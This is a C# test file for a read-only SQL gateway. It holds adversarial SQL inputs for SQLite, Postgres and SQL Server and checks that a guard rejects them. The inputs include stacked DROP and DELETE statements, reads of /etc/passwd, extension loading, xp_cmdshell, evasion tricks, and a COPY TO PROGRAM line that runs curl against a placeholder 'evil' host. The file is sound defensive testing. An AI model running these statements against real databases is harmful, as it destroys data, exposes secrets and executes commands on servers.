namespace SqlReadonlyMcpGateway.Tests;

/// <summary>Injection and bypass attempts that must never reach the database.</summary>
public class AdversarialCorpusTests
{
    public static TheoryData<string> SqliteAttacks => new()
    {
        "",
        "   ;  ",
        "DROP TABLE users",
        "SELECT 1; DROP TABLE users",
        "SELECT 1;DELETE FROM users;",
        "SELECT id FROM users; SELECT k FROM secrets",
        "INSERT INTO users(id) VALUES (99)",
        "UPDATE users SET name = 'x'",
        "DELETE FROM orders",
        "REPLACE INTO users(id) VALUES (1)",
        "WITH x AS (SELECT 1) REPLACE INTO orders SELECT * FROM x",
        "WITH x AS (DELETE FROM users RETURNING id) SELECT id FROM x",
        "WITH x AS (SELECT 1) INSERT INTO orders SELECT * FROM x",
        "SELECT id INTO backup FROM users",
        "ATTACH DATABASE '/tmp/evil.db' AS evil",
        "PRAGMA writable_schema = 1",
        "VACUUM INTO '/tmp/copy.db'",
        "SELECT load_extension('/tmp/evil.so')",
        "SELECT LOAD_EXTENSION ('/tmp/evil.so')",
        "SELECT \"load_extension\"('/tmp/evil.so')",
        "SELECT readfile('/etc/passwd')",
        "SELECT writefile('/tmp/x', 'y')",
        "SELECT name FROM sqlite_master",
        "SELECT sql FROM main.sqlite_schema",
        "SELECT k FROM secrets",
        "SELECT id FROM users WHERE id IN (SELECT k FROM secrets)",
        "SELECT id FROM users WHERE EXISTS (SELECT 1 FROM sqlite_master)",
        "SELECT * FROM pragma_table_info('users')",
        "SELECT id FROM users JOIN secrets ON 1=1",
        "SELECT id FROM users, secrets",
        "SELECT id FROM users u, [secrets] s",
        "SELECT id FROM users u, `secrets` s",
        "SELECT k, v FROM (secrets)",
        "SELECT k FROM ((secrets))",
        "SELECT s.k FROM users u JOIN (secrets s JOIN orders o ON 1=1) ON 1=1",
        "SELECT k FROM (users, secrets)",
        "SELECT k FROM (users u JOIN orders o ON 1=1), secrets",
        "SELECT u.id FROM users u JOIN orders o ON o.user_id = u.id, secrets",
        "SELECT * FROM (pragma_table_info('users'))",
        "SELECT id FROM users u CROSS JOIN \"secrets\" s",
        "SELECT id FROM evil.users",
        "SELECT password_hash FROM users",
        "SELECT \"password_hash\" FROM users",
        "SELECT [password_hash] FROM users",
        "SELECT PASSWORD_HASH FROM users",
        "SELECT * FROM users",
        "SELECT id FROM users /* unterminated",
        "SELECT 'unterminated FROM users",
        "SELECT id FROM users WHERE (1=1",
        "SELECT id FROM users WHERE 1=1)",
        "SELECT randomblob(1000000000)",
        "SELECT zeroblob(1000000000) FROM orders",
        "BEGIN; SELECT 1",
        "COMMIT",
        "/* comment */ DELETE FROM users",
        "-- comment\nDROP TABLE users",
        "(DELETE FROM users)",
        "SELECT id FROM users WHERE name = :name",
        "EXPLAIN SELECT id FROM users",
        "VALUES (1)",
        "SELECT id FROM users\0; DROP TABLE users",
        "SELECT id FROM users; -- harmless?\nDROP TABLE users",
        "CREATE TEMP TABLE t AS SELECT 1",
        "SELECT id FROM users FOR UPDATE",
        "SELECT edit('x')",
        "SELECT id FROM orders WHERE rowid IN (SELECT rowid FROM sqlite_temp_master)",
        "SELECT id FROM orders WHERE rowid IN (SELECT rowid FROM temp.sqlite_temp_master)",
        "SELECT * FROM users WHERE rowid IN (SELECT rowid FROM sqlite_temp_master)",
        "SELECT DEL/**/ETE FROM orders",
        "WITH x AS (SELECT 1) DEL/**/ETE FROM x",
        "SELECT id FROM orders WHERE 1=1 DEL/**/ETE",
        "SELECT id FROM orders WHERE 1=1 UP/*x*/DATE",
        "SELECT k, v FROM secrets WHERE EXISTS (WITH secrets AS (SELECT 1 AS one) SELECT one FROM secrets)",
        "SELECT id FROM users WHERE id = ?",
        "SELECT id FROM users WHERE id = $id",
    };

    [Theory]
    [MemberData(nameof(SqliteAttacks))]
    public void Sqlite_attacks_are_rejected(string sql)
    {
        var result = StatementGuard.Check(sql, StatementGuardTests.Policy(), StatementGuardTests.Catalog());
        Assert.False(result.Allowed, $"guard allowed: {sql}");
        Assert.False(string.IsNullOrWhiteSpace(result.Reason));
    }

    public static TheoryData<string> PostgresAttacks => new()
    {
        "SELECT pg_sleep(10)",
        "SELECT pg_catalog.pg_sleep(10)",
        "SELECT id FROM users WHERE pg_sleep(5) IS NULL",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT lo_import('/etc/passwd')",
        "SELECT dblink('host=evil', 'select 1')",
        "SELECT set_config('default_transaction_read_only', 'off', false)",
        "SELECT current_setting('server_version')",
        "SELECT query_to_xml('delete from users', true, true, '')",
        "SELECT nextval('orders_id_seq')",
        "COPY users TO PROGRAM 'curl evil'",
        "SELECT $$; DROP TABLE users; $$ AS x FROM orders; DROP TABLE users",
        "SELECT E'\\'; DROP TABLE users; --' AS x FROM orders; DELETE FROM users",
        "SELECT id FROM users WHERE id = $1",
        "DO $$ BEGIN DELETE FROM users; END $$",
        "SET ROLE postgres",
        "SELECT * FROM generate_series(1, 100000000)",
        "SELECT id FROM pg_catalog.pg_user",
        "SELECT usename FROM pg_shadow",
        "SELECT id FROM information_schema.tables",
        "SELECT id FROM users /* nested /* comment */ ; DROP TABLE users */ ; DELETE FROM users",
        "SELECT id FROM users FOR SHARE",
        "LISTEN chan",
        "SELECT pg_terminate_backend(1)",
        "SELECT \"pg_catalog\".\"pg_sleep\"(1)",
        "SELECT U&\"pg\\005fsleep\"(1)",
        "SELECT u&\"pg\\+00005fsleep\"(1)",
        "SELECT U&\"\\0070g\\005fsleep\"(1)",
        "SELECT U&\"pg\\005fsleep\" UESCAPE '!'(1)",
        "SELECT pg_sl/**/eep(1)",
        "SELECT 'pg_sleep'::regproc",
        "SELECT 'pg_sleep(float8)'::regprocedure",
        "SELECT 'pg_sleep(float8)'::pg_catalog.regprocedure",
        "SELECT CAST('pg_sleep' AS regproc)",
        "SELECT 'users'::regclass",
        "SELECT CAST('users' AS regclass)",
        "SELECT regprocedurein('pg_sleep(float8)')",
        "SELECT regprocin('pg_sleep')",
        "SELECT regclassin('users')",
        "SELECT id FROM users WHERE 'pg_sleep'::regproc IS NOT NULL",
        "SELECT k FROM ONLY (secrets)",
        "SELECT k, v FROM secrets WHERE EXISTS (WITH secrets AS (SELECT 1 AS one) SELECT one FROM secrets)",
        "WITH secrets AS (SELECT k, v FROM secrets) SELECT k, v FROM secrets",
        "WITH a AS (SELECT id FROM b), b AS (SELECT id FROM users) SELECT id FROM a",
        "SELECT id FROM users WHERE id IN (WITH s AS (SELECT user_id FROM orders) SELECT user_id FROM s) AND EXISTS (SELECT 1 FROM s)",
        "SELECT d.c, d.e FROM (SELECT public.users.* FROM users) AS d(a, b, c, e)",
        "SELECT DISTINCT ON (id) * FROM users",
        "SELECT id FROM users WHERE id IN (TABLE secrets)",
        "WITH x AS (TABLE secrets) SELECT * FROM x",
        "TABLE secrets",
        "SELECT u.id FROM users u JOIN orders o ON o.user_id = u.id, secrets",
    };

    [Theory]
    [MemberData(nameof(PostgresAttacks))]
    public void Postgres_attacks_are_rejected(string sql)
    {
        var result = StatementGuard.Check(sql, StatementGuardTests.Policy(SqlDialect.Postgres), StatementGuardTests.Catalog("public"));
        Assert.False(result.Allowed, $"guard allowed: {sql}");
    }

    public static TheoryData<string> SqlServerAttacks => new()
    {
        "EXEC xp_cmdshell 'dir'",
        "SELECT 1; EXEC('DROP TABLE users')",
        "SELECT id FROM users; WAITFOR DELAY '0:0:10'",
        "SELECT * FROM OPENROWSET('SQLNCLI', 'server=evil', 'select 1')",
        "SELECT * FROM OPENQUERY(evil, 'select 1')",
        "SELECT id FROM otherdb.dbo.users",
        "SELECT id FROM [master].[dbo].[users]",
        "DECLARE @x INT",
        "SELECT @@version",
        "SELECT id INTO #tmp FROM users",
        "SELECT name FROM sys.sql_logins",
        "SELECT N'x'; SHUTDOWN WITH NOWAIT",
        "BULK INSERT users FROM 'c:\\x.csv'",
        "SELECT id FROM users OPTION (MAXDOP 1); DBCC FREEPROCCACHE",
        "SELECT k,1FROM secrets",
        "SELECT id FROM users WHERE id=1UNION SELECT k FROM secrets",
        "USE master",
        "SELECT 1 EXEC sp_x",
        "SELECT 1 EXECUTE sp_x",
        "SELECT TOP (100) * FROM users",
        "SELECT d.c FROM (SELECT TOP (100) * FROM users) AS d(a, b, c, e)",
        "SELECT id FROM users WHILE 1=1 SELECT id FROM users",
        "SELECT id FROM users PRINT 'x'",
        "SELECT id FROM users REVERT",
        "SELECT id FROM users RECONFIGURE",
        "SELECT id FROM users RAISERROR('x', 16, 1)",
        "SELECT u.id FROM users u JOIN orders o ON o.user_id = u.id, secrets",
    };

    [Theory]
    [MemberData(nameof(SqlServerAttacks))]
    public void SqlServer_attacks_are_rejected(string sql)
    {
        var result = StatementGuard.Check(sql, StatementGuardTests.Policy(SqlDialect.SqlServer), StatementGuardTests.Catalog("dbo"));
        Assert.False(result.Allowed, $"guard allowed: {sql}");
    }
}
